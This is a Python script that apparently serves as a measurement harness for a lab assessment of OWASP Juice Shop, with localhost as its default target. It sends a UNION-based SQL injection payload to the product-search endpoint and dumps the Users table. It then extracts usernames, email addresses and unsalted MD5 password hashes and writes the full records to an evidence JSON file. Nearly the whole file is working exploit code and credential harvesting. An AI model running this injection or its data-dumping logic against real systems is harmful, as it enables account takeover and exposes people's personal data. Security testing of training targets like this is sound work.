#!/usr/bin/env python3
"""Measurement harness for the 4-star 'User Credentials' SQLi.

Runs the UNION injection on the product-search endpoint, parses the dumped
Users rows, and reports exactly how many records and which personal-data
fields were exposed. Output feeds Section 3 and the breach-notification template.

Target: JUICE_SHOP_URL env, else http://localhost:3000
"""
import os
import re
import json
import requests

BASE = os.environ.get("JUICE_SHOP_URL", "http://localhost:3000")
PAYLOAD = "qwert')) UNION SELECT id, username, email, password, '5','6','7','8','9' FROM Users--"
MD5 = re.compile(r"^[0-9a-f]{32}$")


def main():
    r = requests.get(f"{BASE}/rest/products/search", params={"q": PAYLOAD}, timeout=20)
    r.raise_for_status()
    rows = r.json().get("data", [])

    # In the UNION, Users columns land in Product fields:
    #   id->id, username->name, email->description, password(hash)->price
    records = []
    for row in rows:
        ident = row.get("description")
        pw = str(row.get("price"))
        if MD5.match(pw):  # a real user credential row
            records.append({"id": row.get("id"), "username": row.get("name"),
                            "identifier": ident, "password_hash": pw,
                            "is_email": isinstance(ident, str) and "@" in ident})

    total = len(records)
    with_email = sum(1 for u in records if u["is_email"])

    print(f"Target: {BASE}")
    print(f"User records exposed      : {total}")
    print(f"  - with email address    : {with_email}")
    print(f"  - internal/no-email acct : {total - with_email}")
    print(f"Password hashes exposed   : {total}  (all MD5, 32 hex - unsalted, crackable)")
    print(f"Fields per record         : id, username, email/identifier, password_hash")
    for u in records[:5]:
        print(f"  - {str(u['identifier']):<32} hash={u['password_hash'][:8]}...  (id {u['id']})")
    print(f"  ... ({total} total)")

    out_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "evidence")
    os.makedirs(out_dir, exist_ok=True)
    out = os.path.join(out_dir, "measurement.json")
    with open(out, "w", encoding="utf-8") as f:
        json.dump({"target": BASE,
                   "user_records_exposed": total,
                   "with_email": with_email,
                   "password_hashes_exposed": total,
                   "hash_algorithm": "MD5 (unsalted)",
                   "fields": ["id", "username", "email/identifier", "password_hash(MD5)"],
                   "records": records}, f, indent=2)
    print(f"\nSaved: {out}")
    print(f"\n==> {total} user accounts (incl. {with_email} emails) + {total} MD5 hashes exposed in ONE request.")


if __name__ == "__main__":
    main()
